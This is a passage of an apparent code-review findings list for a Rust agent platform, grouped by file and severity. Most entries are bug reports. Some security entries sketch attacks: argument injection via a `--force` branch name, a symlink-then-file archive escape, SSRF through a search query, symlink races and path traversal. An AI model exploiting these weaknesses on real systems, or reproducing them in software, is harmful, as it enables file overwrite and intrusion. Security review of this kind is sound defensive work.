- [5662](src/tools/company_os_tools.rs:5662) **security**: Workspace session paths are derived only from sanitize_thread_id(session_id) under one shared root (workspace_session_root()), and the get/close handlers never check the loaded session.json's company_id/task_id against the caller's own scope. Any caller that supplies (or guesses, e.g. a non-default/manually chosen) se…

### `src/tools/company_validation_tools.rs`

- [91](src/tools/company_validation_tools.rs:91) **misleading**: resp.text() fully buffers the entire response body into memory before any size check is applied; the subsequent .chars().take(MAX_BODY_BYTES) only trims the resulting String afterward, so it caps neither memory use nor bytes read from the wire despite the name. This is inconsistent with the genuinely streamed, byte-ca…

### `src/tools/git_tools.rs`

- [327](src/tools/git_tools.rs:327) **misleading**: The tool's schema documents `files` as "space-separated" for staging multiple files, but the whole string is pushed as a single argv element (no whitespace splitting), so `files: "a.txt b.txt"` is passed to git as one literal pathspec containing a space rather than two files, which will fail to match any real file ins…
- [697](src/tools/git_tools.rs:697) **security**: `GitCheckoutTool`'s `branch` parameter is appended to `git checkout` (optionally after `-b`) with no leading-dash guard, unlike the equivalent `remote`/`branch`/`commit` parameters in GitPushTool/GitPullTool/GitDiffTool which explicitly reject values starting with '-'; a value like `--force` or `--orphan` would be int…

### `src/tools/integrated_executor.rs`

- [106](src/tools/integrated_executor.rs:106) **security**: `safe_for_sensitive_data` is derived from a naive substring check for the literal words "password"/"secret" in the tool output text; any leaked credential that doesn't contain those exact words (API keys, tokens, bearer headers, private keys, base64 blobs) is marked `safe: true`, giving false assurance to the social-m…

### `src/tools/secret_scanner.rs`

- [127](src/tools/secret_scanner.rs:127) **logic-error**: The comment says this excludes only the empty-password form `user:@host`, but a URL with no password field at all, e.g. `postgres://myuser@dbhost/mydb`, also contains `@` and no `:@`, so it is wrongly flagged as a 'database_url_with_credentials' critical secret even though no credential is present. This is a false-pos…

### `src/tools/system_tools.rs`

- [117](src/tools/system_tools.rs:117) **security**: `env` with `set` writes arbitrary key/value pairs into the process-global environment with no allowlist or denylist of key names, so once authorized it can flip exactly the security-critical flags this review chunk relies on (e.g. `HSM_ALLOW_PRIVATE_EGRESS`, `HSM_UNSAFE_HOST_BASH`, `HSM_BASH_ARGV_ONLY`, `HSM_DOCKER_BA…
- [263](src/tools/system_tools.rs:263) **copy-paste**: This spawns `df` via a raw `tokio::process::Command` without `apply_minimal_env_tokio`, unlike the `du` fallback four lines below in the same function (and every other subprocess spawn in this file), so `df` inherits the full, unsanitized process environment. This is inconsistent with the codebase-wide 'minimal subpro…
- [830](src/tools/system_tools.rs:830) **security**: `validate_archive_member_path` only rejects member names that are absolute or contain `..`; it never inspects entry types, so a crafted archive containing a symlink member (e.g. `link -> /tmp`) followed by a same-named nested file (`link/pwned`) still passes preflight and can write outside the extraction destination t…

### `src/tools/web_search.rs`

- [370](src/tools/web_search.rs:370) **security**: When the model-supplied `query` starts with `http`, it is sent directly to the Cloudflare crawl API as the URL to fetch, with none of the `validate_outbound_url`/`governed_outbound_client` SSRF vetting used pervasively elsewhere in this codebase for outbound URLs. The immediate SSRF blast radius is smaller because Clo…

### `src/tui_agent_hub.rs`

- [67](src/tui_agent_hub.rs:67) **dead-code**: This entire 352-line file is never referenced by a `mod tui_agent_hub;` declaration anywhere in the crate (src/lib.rs only declares tui_codex_style behind the tui-surfaces feature), so it does not compile into any binary and every function in it (draw_agent_hub, draw_sidebar, draw_quick_actions, etc.) is unreachable.

### `src/tui_codex_style.rs`

- [329](src/tui_codex_style.rs:329) **logic-error**: input_text.len() is a byte count, not a character/column count, so the cursor block is drawn at the wrong x-position as soon as input_text contains any multi-byte UTF-8 character (accented letters, emoji, etc.), drifting further right than the actual glyph position with every such character.

### `src/typedb/mod.rs`

- [56](src/typedb/mod.rs:56) **dead-code**: Nothing in the crate declares `mod typedb;` (checked src/lib.rs and the whole repo) and `typedb_driver` is not a Cargo.toml dependency at all, so this file and its five submodules (client.rs, schema.rs, agent_graph.rs, memory_graph.rs, promise_graph.rs — roughly 1,470 lines) are entirely unreachable and would not even…

## Low severity (563)

### `src/agent.rs`

- [65](src/agent.rs:65) **misleading**: calculate_jw computes E as growth × learning_rate only; task_complexity is neither a parameter nor used.
- [164](src/agent.rs:164) **logic-error**: Every other path clamps the bid to [0,1] (line 330), but this early return is unclamped. With bid_bias up to 5.0 it can return 2.5, outbidding every non-empty association set.
- [294](src/agent.rs:294) **magic-constant**: AssociationType has 9 variants (consensus.rs:58-92), so type_diversity can reach 1.5 and the comment is wrong. Explorer scores are inflated before the final min(1.0).

### `src/agent_core/agent.rs`

- [67](src/agent_core/agent.rs:67) **dead-code**: This locks the queue, creates an unused empty MessageQueue labelled 'Clone for callback', and drops both. No callback is ever set up.
- [74](src/agent_core/agent.rs:74) **logic-error**: Both modes end up calling loop_core.run once per message in the same order: OneAtATime drains one per iteration and AllAtOnce drains all and iterates. QueueMode therefore has no observable effect in Agent::run.
- [230](src/agent_core/agent.rs:230) **slop**: test_agent_builder builds an agent and discards it without asserting anything, so it cannot fail unless construction panics.

### `src/agent_core/attachments.rs`

- [34](src/agent_core/attachments.rs:34) **misleading**: Attachment::image labels every image as image/png whatever its bytes are, so JPEG, GIF, or WebP data is mislabelled.
- [93](src/agent_core/attachments.rs:93) **security**: The symlink refusal is a check-then-open race: symlink_metadata at line 67 and this open, which follows symlinks, are separate path lookups, and parent-directory symlinks are never checked. Swapping the path between the two calls defeats the guard; O_NOFOLLOW would close it.

### `src/agent_core/context_cache.rs`

- [80](src/agent_core/context_cache.rs:80) **slop**: Re-anchoring only resets prefix_len to the same prefix_end, so apply() always marks exactly messages[..prefix_end] whatever the hash or TTL. The invalidation and TTL machinery has no observable effect.

### `src/agent_core/loop_core.rs`

- [55](src/agent_core/loop_core.rs:55) **misleading**: A stale doc line left over from add_tool now sits on tool_names, which returns the registered tool names rather than adding one.
- [183](src/agent_core/loop_core.rs:183) **logic-error**: On a transport error (and on the TurnLimitExceeded return at 164-168, which clears the flag but emits no Done), the loop exits early. After a transport error is_processing stays true and no Done or TurnComplete event is emitted.

### `src/agent_core/mod.rs`

- [36](src/agent_core/mod.rs:36) **dead-code**: The field is serialized and cleared but nothing in the crate ever pushes to it.
- [73](src/agent_core/mod.rs:73) **logic-error**: clear() resets the conversation and turn_count but keeps executed_tool_calls and run_id. After a clear, recycled tool ids (see transport.rs:75) still replay stale results from the old conversation.
- [246](src/agent_core/mod.rs:246) **magic-constant**: The default model for every AgentLoop and ModelConfig is a hardcoded third-party 'uncensored' abliterated GGUF build, used whenever no env override exists.

### `src/agent_core/transport.rs`

- [155](src/agent_core/transport.rs:155) **magic-constant**: config.api_url defaults to 'http://localhost:11434', which already contains the port, and a hardcoded 11434 is passed as well. Depending on the ollama-rs version, the configured port is either overridden or duplicated; other call sites pass a host without a port.

### `src/api/appliance.rs`

- [281](src/api/appliance.rs:281) **security**: The server stores the PKCE verifier and performs the token exchange itself, yet also returns the secret verifier to the caller. This exposes it to browser, JS, and logs for no functional reason.
- [628](src/api/appliance.rs:628) **misleading**: The thread-id sanitizer maps '.' to '_' and appends a hash, so an upload named report.pdf is stored as report_pdf-<hash> without its extension. Tools that later look up the file by name or type will not find it.

### `src/api/mod.rs`

- [402](src/api/mod.rs:402) **misleading**: Every 503 becomes WorldNotReady, and its message ignores the original text. upsert_trust's 'Federation meta-graph not initialized' therefore reaches clients as 'World not initialized'.
- [644](src/api/mod.rs:644) **logic-error**: The unauthenticated health probe uses reqwest::get, which has no timeout, so a blackholed OLLAMA_HOST hangs /api/health. It also reports 'degraded' whenever Ollama is absent, even on deployments that do not use it.
- [662](src/api/mod.rs:662) **magic-constant**: The health endpoint hardcodes the version string instead of using env!("CARGO_PKG_VERSION"), so it never reflects the running build.

### `src/api/openai_v1.rs`

- [101](src/api/openai_v1.rs:101) **misleading**: content_to_string does handle array (multi-part) content by joining the parts' text fields, so the doc contradicts the code.
- [161](src/api/openai_v1.rs:161) **misleading**: Nothing in src/, crates/, or scripts/ logs a warning for HSM_OPENAI_PASSTHROUGH_OPEN; the only reference is check_auth's silent early return.
- [609](src/api/openai_v1.rs:609) **misleading**: The doc paragraph for chat_completions_authorized_for_company is attached to shared_llm_client, which does not execute anything. The real function at line 630 is left undocumented.
- [815](src/api/openai_v1.rs:815) **concurrency**: The streaming turn runs on a detached task that is never joined or cancelled. When the SSE client disconnects, sends fail silently and the provider call keeps running and spending tokens to completion.

### `src/architecture_blueprint.rs`

- [51](src/architecture_blueprint.rs:51) **dead-code**: It has no callers anywhere, and it would bake the build machine's CARGO_MANIFEST_DIR into the binary as a runtime path.

### `src/auth.rs`

- [38](src/auth.rs:38) **dead-code**: last_used_at and usage_count are persisted but never updated on validation, so they always read None and 0.
- [348](src/auth.rs:348) **dead-code**: require_auth, AuthState, AuthenticatedUser, has_permission, create_api_key and authenticate have no callers in src/, crates/ or tests/; teamd uses only require_tenant_auth.
- [439](src/auth.rs:439) **stub-or-fake**: Key ownership is hardcoded to a placeholder owner, marked by a TODO in auth core.
- [529](src/auth.rs:529) **swallowed-error**: This is teamd's fallback constructor after a load failure, and it discards the directory-creation error. The failure only resurfaces later as a persist() error when the first tenant key is created.

### `src/autocontext/agent_loop.rs`

- [108](src/autocontext/agent_loop.rs:108) **magic-constant**: Whether Staged validation runs is silently coupled to an unrelated scoring threshold via an unexplained 0.7. The default 0.65 never enables it.
- [312](src/autocontext/agent_loop.rs:312) **slop**: Padding to strategies_per_gen pushes identical copies of the same template strategy. Each copy is then fully executed and scored with extra LLM calls, adding no diversity.
- [494](src/autocontext/agent_loop.rs:494) **misleading**: The branch logs 'rolling back' and says 'Mark as failed in generation', but it marks nothing and rolls back nothing. The pipeline's advertised rollback is a no-op.
- [537](src/autocontext/agent_loop.rs:537) **misleading**: The comment promises 'swap two steps, or modify parameters', but mutation is a deterministic swap(0, len/2) that leaves Step.index stale and never touches parameters. Mutating the same playbook always yields the same strategy.
- [541](src/autocontext/agent_loop.rs:541) **logic-error**: The strategy description becomes the next playbook's name, so names nest each generation ("Mutated: Coached: Mutated: X"). The name-based upsert at line 474 therefore rarely matches, and near-duplicates accumulate until pruned.
- [598](src/autocontext/agent_loop.rs:598) **magic-constant**: The tool list offered to the LLM is hardcoded rather than taken from the registry, so it can name tools that are not registered or omit ones that are.

### `src/autocontext/distillation.rs`

- [159](src/autocontext/distillation.rs:159) **dead-code**: select_tier never returns Auto, as the arm's own comment admits, so this branch is unreachable.
- [185](src/autocontext/distillation.rs:185) **security**: call_frontier posts directly to provider APIs with an env key, bypassing the model gateway's budget, spend recording and redaction that OllamaClient applies. It has no production callers today but is publicly re-exported.
- [245](src/autocontext/distillation.rs:245) **swallowed-error**: A 2xx response whose first content block is not text (thinking or tool_use), or with an unexpected shape, returns Ok(""). route_query then skips the local fallback.
- [272](src/autocontext/distillation.rs:272) **misleading**: The input contains only the scenario and strategy description; step descriptions are never included.
- [313](src/autocontext/distillation.rs:313) **misleading**: to_json only builds and returns a JSON value; nothing is written to disk.

### `src/autocontext/harness.rs`

- [215](src/autocontext/harness.rs:215) **dead-code**: This lowercases the entire artifact under a 'Quick keyword check first' comment, but the value is never used and no keyword check against the content exists.
- [238](src/autocontext/harness.rs:238) **logic-error**: The judge verdict is a substring test, so replies like "NO, not YES" or "YESTERDAY..." count as a pass.
- [282](src/autocontext/harness.rs:282) **misleading**: ScenarioBuilder asks the LLM for expected outputs, but validate_staged never compares them. A staged scenario passes whenever the harness completes, whatever the output.

### `src/autocontext/mod.rs`

- [113](src/autocontext/mod.rs:113) **logic-error**: Scenario and trigger words are substring-matched (the same happens at line 224), so "search" matches "research" and one-letter words match nearly any query, inflating relevance.

### `src/autocontext/storage.rs`

- [243](src/autocontext/storage.rs:243) **security**: The symlink refusal is check-then-open: File::open at line 260 follows symlinks, so a swap between the two calls defeats it. It needs O_NOFOLLOW-style opening to hold.

### `src/autocontext/validation.rs`

- [215](src/autocontext/validation.rs:215) **slop**: Every score deduction also pushes an issue, so when issues is empty the score is 1.0 and the `score >= 0.5` check can never fire.

### `src/autonomous_team.rs`

- [529](src/autonomous_team.rs:529) **misleading**: bid() is called backward-compatible with 'identical weights', but the cold-start formula changed keyword, proactivity and domain weights, and the 0.25→0.4 per-hit scale. Its own test notes the old formula gave a different spread.
- [585](src/autonomous_team.rs:585) **misleading**: The 'domain history bonus' averages the member's success rate across all domains and ignores the task's domain. One blog success adds up to 0.20 to the Writer's bid for any task, close to the 0.22 a keyword hit earns.
- [1084](src/autonomous_team.rs:1084) **stub-or-fake**: Placeholder brand text is injected into every agent system prompt whenever brand_context.json is missing or unreadable.
- [1325](src/autonomous_team.rs:1325) **dead-code**: The field is never read and kept alive with #[allow(dead_code)] 'for future API headers'.
- [1333](src/autonomous_team.rs:1333) **swallowed-error**: A directory-creation failure is discarded, so publish later fails with a less specific write error.
- [1365](src/autonomous_team.rs:1365) **misleading**: lookback_hours is ignored here and in read_activity; both always return the whole file.
- [1620](src/autonomous_team.rs:1620) **logic-error**: The bottom-3 slice overlaps the top-5 slice whenever there are fewer than 8 items, so the same content can be emitted as both high-engagement (+1) and low-engagement (-1).
- [1759](src/autonomous_team.rs:1759) **logic-error**: bid_with_context includes fresh rand noise, and max_by recomputes both bids on every comparison, so the comparator is inconsistent and the winner is not the argmax of any single set of bids.

### `src/batch_runner.rs`

- [428](src/batch_runner.rs:428) **swallowed-error**: A malformed, oversized or non-regular credit_feedback.json, which load_credit_feedback deliberately rejects, is silently treated as 'no feedback', and the run proceeds without any warning.
- [468](src/batch_runner.rs:468) **swallowed-error**: A failed credit-feedback write is discarded, so the next batch silently runs without the biases this batch was supposed to produce.
- [584](src/batch_runner.rs:584) **dead-code**: run_agent_bidding clones and returns the full action Vec, but its only caller discards the value.
- [880](src/batch_runner.rs:880) **magic-constant**: epsilon_draw is |sin(x)|, which follows an arcsine distribution rather than a uniform one, so P(|sin|<0.15) is about 9.6%, not the 15% exploration rate the threshold implies. It is also a hand-rolled pseudo-random draw, although base_rng is available.
- [1430](src/batch_runner.rs:1430) **logic-error**: The real-LLM council path draws complexity, urgency and fallback values from thread_rng, which ignores the --seed-base determinism contract. It also hardcodes use_llm=true and feedback=None (line 1468-1470), so enable_llm_deliberation and the credit feedback are ignored on this path.
- [1526](src/batch_runner.rs:1526) **copy-paste**: This function is a 90-line copy of learned_mode_selection_with_bias that differs only in its random source. Its comment claims the hardcoded weights came from softmax regression, while the original copy (line 1345) says they came from grid search, and neither describes training code.
- [1614](src/batch_runner.rs:1614) **misleading**: 0..=35 covers 36 of the 100 buckets and the catch-all covers 86..=99 (14 buckets), so the comments' 35%/15% split is off by one. The same pattern is duplicated at lines 1431-1447.
- [1901](src/batch_runner.rs:1901) **dead-code**: The harvested counter is incremented in three branches of the replay loop but never read, because the composite score uses only skills_promoted_total.
- [2069](src/batch_runner.rs:2069) **slop**: skill_bank is cloned on every replay sample for every decision and then touched only by this no-op statement, which exists to silence an unused warning.
- [2208](src/batch_runner.rs:2208) **misleading**: Updates happen every 10 ticks with base decay 0.95, so trust after 100 ticks is about 0.7*0.95^10 ≈ 0.42. Reaching the 0.1 floor takes about 38 updates, or roughly 380 ticks.

### `src/bench/mod.rs`

- [476](src/bench/mod.rs:476) **misleading**: SimpleCouncil::tally_votes uses 0.66/0.33 thresholds with a Defer outcome and finite-weight sanitization, while this copy uses a bare >0.5 majority. The 'council/tally_*' benchmark times a divergent reimplementation, not production code.

### `src/bg_event.rs`

- [23](src/bg_event.rs:23) **dead-code**: BgEvent::QueryResult is matched in main.rs:6444 but never constructed anywhere in src/, so that handler arm is unreachable.

### `src/bin/batch_experiment.rs`

- [154](src/bin/batch_experiment.rs:154) **swallowed-error**: A mistyped --seed-base value silently becomes None, so the run falls back to a time-based seed and the requested reproducibility is lost. Every numeric flag in this parser behaves the same way.
- [313](src/bin/batch_experiment.rs:313) **logic-error**: An unknown flag is skipped without consuming its value, so for example `--agents 5` turns '5' into the RUNS positional without any warning.
- [560](src/bin/batch_experiment.rs:560) **logic-error**: The 'Next steps' hint assumes the output dir is argv[3], but options are interleaved with positionals (e.g. `--kuramoto 20 1000 out` puts '1000' at index 3), so it prints the wrong path. config.output_dir holds the correct value.

### `src/bin/conductord.rs`

- [91](src/bin/conductord.rs:91) **misleading**: The comment says OLLAMA_MODEL overrides only the CLI defaults, but it overrides explicitly passed --llm-scorer-model and --optimize-model values too.
- [103](src/bin/conductord.rs:103) **logic-error**: Clamping the temperature to [0.001, 1.0] silently caps any --softmax-temperature above 1. It also makes the greedy `temperature <= 0.0` branch and the non-finite fallback in sample_softmax unreachable.
- [136](src/bin/conductord.rs:136) **concurrency**: tokio::time::interval panics on a zero period, and this runs inside a detached tokio::spawn whose JoinHandle is dropped. `--auto-interval-ms 0` (or --optimize-interval-ms 0) silently kills the loop while the server keeps running.
- [224](src/bin/conductord.rs:224) **swallowed-error**: A failed GRPO update is discarded, and those rewards are lost for good because the bids were already drained.
- [413](src/bin/conductord.rs:413) **swallowed-error**: An LLM judge failure silently scores the bid 0.5. If the judge is down, selection degrades to uniform-random while still running as the 'LLM scorer'.

### `src/bin/deep_test.rs`

- [365](src/bin/deep_test.rs:365) **misleading**: The failure message labels the value 'cant_AC' but prints !cant_share, which is the can-share value, so the diagnostic is inverted.
- [422](src/bin/deep_test.rs:422) **misleading**: The check passes as 'Synchronization maintained/improved' even when the order parameter drops by up to 20%.
- [881](src/bin/deep_test.rs:881) **logic-error**: If the wrong delegate is chosen, the else branch only prints info, so this 'Correct: most reliable agent selected' check can never fail. The same applies to the hint check at line 582, and many sections call t.pass unconditionally.
- [902](src/bin/deep_test.rs:902) **misleading**: This builds a fresh client whose metrics start at Arc::new(LlmMetrics::default()), so the printed 'LLM Metrics' line always shows 0 requests and ignores the client used in test 1.

### `src/bin/hsm_a2a_adapter.rs`

- [208](src/bin/hsm_a2a_adapter.rs:208) **slop**: The scheduled job's only action is a tracing::debug! line, so a background interval runs forever and does nothing.
- [251](src/bin/hsm_a2a_adapter.rs:251) **misleading**: Every failure, including an unknown method (JSON-RPC -32601) and invalid params, returns HTTP 200 with the same code 1003. The handler's `Err((StatusCode, ..))` return type is never used.
- [390](src/bin/hsm_a2a_adapter.rs:390) **stub-or-fake**: delegate_task runs Hermes synchronously to completion before responding, so a hardcoded 30-second ETA is meaningless.
- [508](src/bin/hsm_a2a_adapter.rs:508) **security**: The symlink and regular-file check (line 500) and this open are separate steps, so a symlink swapped in between is followed. The other writes (lines 354-356, 385, 546, 569) use fs::write with no symlink check at all.
- [539](src/bin/hsm_a2a_adapter.rs:539) **dead-code**: state.artifacts is written here and read nowhere, so every handed-off artifact (up to 1 MiB each) accumulates in memory without bound for no purpose.

### `src/bin/hsm_autoreason.rs`

- [35](src/bin/hsm_autoreason.rs:35) **misleading**: It refers to a `--jsonl-field` flag that does not exist; the actual flag is `--jsonl-fields`.
- [128](src/bin/hsm_autoreason.rs:128) **logic-error**: take() is applied before the blank-line skip and before field extraction, so blank lines and rows without a matching field use up --jsonl-limit. The run can process fewer prompts than requested, or bail with "Provide --prompt...".

### `src/bin/hsm_bench.rs`

- [8](src/bin/hsm_bench.rs:8) **misleading**: --filter does not limit which benchmarks run: bench::run_all() runs the whole suite, and line 35 only drops non-matching results afterwards.

### `src/bin/hsm_business_pack.rs`

- [20](src/bin/hsm_business_pack.rs:20) **magic-constant**: The starter templates are located through the build machine's source path baked in at compile time. An installed or distributed binary run elsewhere reports "starter directory missing" for every starter.

### `src/bin/hsm_cc_orchestrate.rs`

- [43](src/bin/hsm_cc_orchestrate.rs:43) **misleading**: This doc comment is attached to the `--json` flag, which prints the run as JSON and has nothing to do with HSM_HARNESS_LOG, so `--help` misdescribes the flag.
- [83](src/bin/hsm_cc_orchestrate.rs:83) **logic-error**: Any unrecognized --review-mode, such as a `fullmesh` typo, silently runs round_robin; the chosen mode is echoed only in --out-json.

### `src/bin/hsm_company_os_migrate.rs`

- [12](src/bin/hsm_company_os_migrate.rs:12) **misleading**: connect_optional_for_migration explicitly refuses the runtime URL as a fallback ("runtime credentials are never a fallback"). Following this hint by setting only HSM_COMPANY_OS_DATABASE_URL just produces a different error.

### `src/bin/hsm_console.rs`

- [119](src/bin/hsm_console.rs:119) **swallowed-error**: A malformed cwd .env is silently ignored, while the contract env files right above log a parse warning. A broken .env therefore just leaves vars unset with no signal.
- [124](src/bin/hsm_console.rs:124) **logic-error**: The credential-boundary validation, policy load and telemetry init run before Args::parse. A misconfigured boundary mode therefore makes even `--help` and `--config-check` fail, although --config-check is the diagnostic meant for exactly that misconfiguration.
- [147](src/bin/hsm_console.rs:147) **logic-error**: The bearer requirement runs before the diagnostic-only exits, so --dump-composition, --dump-profile and --profile-diff, which never serve HTTP, refuse to run without HSM_COMPANY_API_BEARER_TOKEN.
- [148](src/bin/hsm_console.rs:148) **logic-error**: `.ok().or_else(...)` stops at a set-but-empty HSM_COMPANY_API_BEARER_TOKEN and never falls back to HSM_COMPANY_API_TOKEN. http_ops::configured_company_api_transport_token filters empties before falling back, so startup refuses a config the runtime auth layer would accept.

### `src/bin/hsm_council_demo.rs`

- [193](src/bin/hsm_council_demo.rs:193) **dead-code**: estimate_complexity() at line 195 unconditionally overwrites self.complexity, so this hand-set value is a dead store and the Debate scenario never runs at the intended complexity.
- [302](src/bin/hsm_council_demo.rs:302) **copy-paste**: The fallback sub-tasks are paired by index with `labels`, but fallback 0 (data residency) is sent under "Security / compliance" and fallback 1 (AuthN/Z and audit) under "Data & tenancy". The first two are swapped.

### `src/bin/hsm_creds.rs`

- [600](src/bin/hsm_creds.rs:600) **swallowed-error**: A stdin read failure is silently turned into an empty passphrase, and the vault is opened with it. The user sees a misleading decrypt or open error instead of the real I/O failure, and an empty-passphrase vault opens with no prompt at all.
- [666](src/bin/hsm_creds.rs:666) **logic-error**: The .env/shell parser neither strips an `export ` prefix nor inline `# comments`. A shell-style `export OPENAI_API_KEY=sk # prod` line is stored under the name "export OPENAI_API_KEY" with the value "sk # prod".
- [718](src/bin/hsm_creds.rs:718) **logic-error**: The box width uses byte length, so titles containing multi-byte characters, such as the "SCAN RESULTS — N finding(s)" banner with an em dash, draw a border wider than the text.
- [724](src/bin/hsm_creds.rs:724) **copy-paste**: This duplicates broker::to_env_var_name but uses to_ascii_uppercase instead of to_uppercase, so for non-ASCII names the var that `verify` checks differs from the one the broker injects. The comment at line 509 claims they match.

### `src/bin/hsm_daemon.rs`

- [18](src/bin/hsm_daemon.rs:18) **misleading**: The daemon is presence-only and claims no tasks; the same stale wording is in the error at line 165. The usage example at lines 24-27 also omits the required HSM_DAEMON_CREDENTIAL, so following it fails at startup.
- [367](src/bin/hsm_daemon.rs:367) **swallowed-error**: If installing the SIGINT handler fails, ctrl_c() returns Err immediately and the discarded result makes the task deregister and call process::exit(0) right after startup, with no error logged.
- [398](src/bin/hsm_daemon.rs:398) **dead-code**: send_heartbeat maps every failure, including send errors, to Ok(HeartbeatOutcome::Rejected) and never returns Err, so this arm is unreachable.

### `src/bin/hsm_dream_snapshot_dedupe.rs`

- [61](src/bin/hsm_dream_snapshot_dedupe.rs:61) **misleading**: The module says it retires duplicate "Dream routing snapshot" rows, but both queries delete every duplicate (title, body) row with source dream_engine, not only routing-snapshot titles.

### `src/bin/hsm_full_blend_gate.rs`

- [111](src/bin/hsm_full_blend_gate.rs:111) **magic-constant**: The baseline thresholds 0.7315, 0.8360 and 0.7517 are repeated as literals (lines 111, 116, 256, 261, 266), while the auto floors are named constants. The whole main is also a copy of the library test in full_blend_bench.rs, which lacks the auto-route floors, so the two gates can drift apart.

### `src/bin/hsm_inbox_ingest.rs`

- [177](src/bin/hsm_inbox_ingest.rs:177) **logic-error**: The error body is read fully with no size cap and only then truncated. MAX_ERROR_BYTES is applied as a character count (`chars().take`), not bytes.
- [237](src/bin/hsm_inbox_ingest.rs:237) **logic-error**: The env override is keyed on the value equalling the default, so an explicit `--poll-interval 30` is silently replaced by HSM_EMAIL_INGEST_POLL_INTERVAL. The CLI flag should be an Option.

### `src/bin/hsm_longmemeval.rs`

- [560](src/bin/hsm_longmemeval.rs:560) **dead-code**: --traces only turns on in-memory trace collection, and runner.take_traces() is never called. --trace-output instead receives the RankedContextResult ctx whether or not --traces is set, so the flag has no observable effect.
- [609](src/bin/hsm_longmemeval.rs:609) **misleading**: The question prompt always refers to "the temporal fact sheet above", but the sheet is only inserted with --use-temporal-facts. The CoT path and the verifier, by contrast, use the fact sheet even when that flag is off.

### `src/bin/hsm_memory_embed_backfill.rs`

- [183](src/bin/hsm_memory_embed_backfill.rs:183) **misleading**: Rows skipped for empty text still have a NULL embedding_vec, so subtracting `skipped_empty` undercounts what is still missing. `done` can also include no-op view updates (see line 126).

### `src/bin/hsm_meta_harness.rs`

- [682](src/bin/hsm_meta_harness.rs:682) **misleading**: `results` is sorted by `objective_ci95_lower` first and objective second (line 625), so the list is not ordered by objective score.
- [716](src/bin/hsm_meta_harness.rs:716) **misleading**: The suggested flag is rejected by clap because a SetTrue bool takes no value. docs/EVAL_AND_META_HARNESS.md:159 repeats the same advice.

### `src/bin/hsm_otel_ledger_backfill.rs`

- [104](src/bin/hsm_otel_ledger_backfill.rs:104) **swallowed-error**: `flush()` only logs a warning on failure, and the binary then prints "exported N run(s)" whether or not any span reached the collector.

### `src/bin/hsm_outer_loop.rs`

- [42](src/bin/hsm_outer_loop.rs:42) **misleading**: The value is used as `current_dir` for `cargo check`. A user following cargo's `--manifest-path Cargo.toml` convention gets a "Not a directory" spawn failure.
- [166](src/bin/hsm_outer_loop.rs:166) **security**: The spec's `name` is interpolated into the output path unsanitized, so a name containing `/../` writes the result file outside `runs/`.
- [253](src/bin/hsm_outer_loop.rs:253) **misleading**: The query filters are an exclusive if/else chain, so `--harness` combined with `--min-objective` or `--run-dir-contains` silently ignores all but the first filter present.

### `src/bin/hsm_transcript_indexer.rs`

- [135](src/bin/hsm_transcript_indexer.rs:135) **dead-code**: Line 119 already `continue`s for any name not ending in ".json", and "*_status.jsonl" does not end in ".json", so this branch is unreachable.
- [374](src/bin/hsm_transcript_indexer.rs:374) **misleading**: The "(N closed)" summary counts every close record on disk, including those for delegations excluded by `--since` or missing entirely, not closed delegations among those indexed.

### `src/bin/hsm_vcs_broker.rs`

- [86](src/bin/hsm_vcs_broker.rs:86) **swallowed-error**: If SIGTERM/SIGINT handler installation fails, the shutdown future resolves immediately after a single eprintln. The broker stops serving right after startup and the process still exits 0.

### `src/bin/hsm_vcs_broker_probe.rs`

- [445](src/bin/hsm_vcs_broker_probe.rs:445) **concurrency**: On a read timeout or error, the `?` returns before `child.wait()`. The spawned supervisor process is neither killed nor reaped.
- [483](src/bin/hsm_vcs_broker_probe.rs:483) **security**: `workspace_slug` and `repository_slot` from the result JSON are joined into root-owned paths and read (payload.txt) before any validation against the ledger at line 546. `repository_slot` is never compared to anything; it is only checked to exist.

### `src/bin/hypergraphd.rs`

- [252](src/bin/hypergraphd.rs:252) **security**: The state-mutating routes (/tick, /apply_action, /grpo_update, /api/role_prompts, /api/message) and the monolith proxies have no authentication at all. Only the loopback default for `--bind` protects them, and `--bind` accepts any address.
- [406](src/bin/hypergraphd.rs:406) **concurrency**: bincode serialization, a blocking `fs::write` and `export_json` run on the async executor while holding the world RwLock guard, stalling the worker and every writer on each tick or action.
- [514](src/bin/hypergraphd.rs:514) **swallowed-error**: Detached tasks write the reward-log rows and discard their errors, so reward persistence failures are invisible.
- [538](src/bin/hypergraphd.rs:538) **stub-or-fake**: `/api/context` always returns an empty context regardless of world state; it is a placeholder served as a real endpoint.
- [709](src/bin/hypergraphd.rs:709) **swallowed-error**: A RooDB query failure becomes `{"ok": true, "rows": []}`, so a failure looks like an empty result. The same pattern appears for reward logs at line 738.
- [816](src/bin/hypergraphd.rs:816) **dead-code**: `local_visual_list` swallows its read_dir error with `.ok()` and always returns Ok, so this error fallback can never fire. The GET handler also calls `create_dir_all` as a side effect.
- [888](src/bin/hypergraphd.rs:888) **security**: The percent-decoded path parameter is interpolated unencoded into the upstream monolith URL (also for DELETE at line 923). A name containing `../`, `?` or `#` can redirect the proxied GET/DELETE to other monolith endpoints.
- [972](src/bin/hypergraphd.rs:972) **misleading**: The local fallback reports ok:true and "captured your input, updated memory/graph, and advanced one learning tick" even when `learn_from_interaction` did nothing (empty text, or fewer than 2 agents triggers an early return). The council fallback at line 997 has the same problem.
- [1428](src/bin/hypergraphd.rs:1428) **stub-or-fake**: `/api/state` reports zeroed skills even though the world's skill_bank is available (`components_skills` computes it at line 684). Council, DKS, CASS, LLM, email, federation and chat_context are likewise always hardcoded defaults.

### `src/bin/integration_test.rs`

- [250](src/bin/integration_test.rs:250) **stub-or-fake**: The /tool bash check passes whether or not the tool output appears, and the success branch accepts any reply containing "hello". Only a hard Err can fail it.
- [291](src/bin/integration_test.rs:291) **stub-or-fake**: The natural-language tool-call check counts as passed even when no tool call happened, so it cannot fail except by a hard error.
- [326](src/bin/integration_test.rs:326) **stub-or-fake**: The Telegram check only constructs a struct from `TelegramConfig::default()` and unconditionally counts a pass; no behavior is exercised.
- [416](src/bin/integration_test.rs:416) **stub-or-fake**: The email classifier check passes whatever category is returned, so a misclassified newsletter is still reported as a pass.

### `src/bin/investigate.rs`

- [4](src/bin/investigate.rs:4) **misleading**: The usage doc shows `--new`, `--list`, `--resume` and `--repl` flags, but the CLI defines subcommands (`new`, `list`, ...), so the documented invocations are rejected by clap.
- [173](src/bin/investigate.rs:173) **misleading**: This writes an identity mapping (id→id) into the shared harness resume map that hsm_a2a_adapter uses for task→resume lookups, which adds noise. A resume-map load or save error also fails `new`/`resume` after the session was already created.
- [414](src/bin/investigate.rs:414) **swallowed-error**: `investigate query` prints the failure and returns Ok(()), so scripts see exit code 0 on a failed investigation.

### `src/bin/kb_builder.rs`

